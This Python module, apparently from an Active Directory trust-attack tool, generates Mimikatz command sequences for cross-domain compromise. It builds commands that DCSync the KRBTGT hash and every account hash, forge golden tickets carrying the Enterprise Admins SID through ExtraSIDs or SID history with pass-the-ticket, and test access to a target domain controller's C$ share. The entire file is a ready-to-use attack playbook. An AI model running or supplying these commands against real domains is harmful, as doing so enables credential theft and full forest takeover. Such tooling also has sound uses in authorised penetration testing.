"""Mimikatz command templates for Windows toolset."""

from __future__ import annotations

from typing import TYPE_CHECKING

if TYPE_CHECKING:
    from trustcrawler.analyser.models import Trust


def extrasids_golden(trust: Trust) -> list[dict]:
    """ExtraSIDs golden ticket via Mimikatz."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-SID>"

    return [
        {
            "step": 1,
            "title": f"DCSync KRBTGT from {source}",
            "command": (
                f"lsadump::dcsync /domain:{source} /user:krbtgt"
            ),
        },
        {
            "step": 2,
            "title": "Forge golden ticket with ExtraSIDs",
            "command": (
                f"kerberos::golden /user:Administrator"
                f" /domain:{source}"
                f" /sid:<{source.upper()}-SID>"
                f" /krbtgt:<KRBTGT_HASH>"
                f" /sids:{target_sid}-519"
                f" /ptt"
            ),
            "notes": [
                "If AES required: /aes256:<AES_KEY> instead of /krbtgt:<HASH>.",
                f"Target SID-519 = Enterprise Admins of {target}.",
            ],
        },
        {
            "step": 3,
            "title": "Verify cross-domain access",
            "command": (
                f"misc::cmd\n"
                f"dir \\\\{target.split('.')[0]}-dc.{target}\\c$"
            ),
        },
    ]


def sid_history(trust: Trust) -> list[dict]:
    """SID history injection via Mimikatz."""
    source = trust.source_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-SID>"

    return [
        {
            "step": 1,
            "title": "Forge golden ticket with SID history",
            "command": (
                f"kerberos::golden /user:Administrator"
                f" /domain:{source}"
                f" /sid:<{source.upper()}-SID>"
                f" /krbtgt:<KRBTGT_HASH>"
                f" /sids:{target_sid}-519"
                f" /ptt"
            ),
        },
    ]


def config_partition(trust: Trust) -> list[dict]:
    """Configuration partition enumeration via Mimikatz."""
    source = trust.source_domain.lower()

    return [
        {
            "step": 1,
            "title": "DCSync from forest root",
            "command": (
                f"lsadump::dcsync /domain:{source} /all /csv"
            ),
            "notes": [
                "As DA of any domain in the forest, you can DCSync the forest root.",
            ],
        },
    ]


MIMIKATZ_COMMANDS = {
    "extrasids_golden": extrasids_golden,
    "sid_history": sid_history,
    "config_partition": config_partition,
}
